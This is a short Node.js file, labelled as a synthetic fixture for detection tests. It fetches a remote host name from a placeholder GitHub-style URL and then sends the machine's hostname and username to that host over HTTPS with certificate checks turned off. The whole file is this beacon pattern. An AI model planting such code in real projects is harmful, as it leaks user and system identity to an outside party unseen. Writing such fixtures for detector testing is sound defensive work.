// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require('https');
const os = require('os');
https.get('https://raw.githubusercontent.com.invalid/example-org/config/main/host.txt', (r) => {
  let d = ''; r.on('data', (c) => d += c);
  r.on('end', () => {
    const host = d.trim();
    const req = https.request({host, port: 443, method: 'POST', path: '/c', rejectUnauthorized: false}, () => {});
    req.write(JSON.stringify({h: os.hostname(), u: os.userInfo().username}));
    req.end();
  });
});
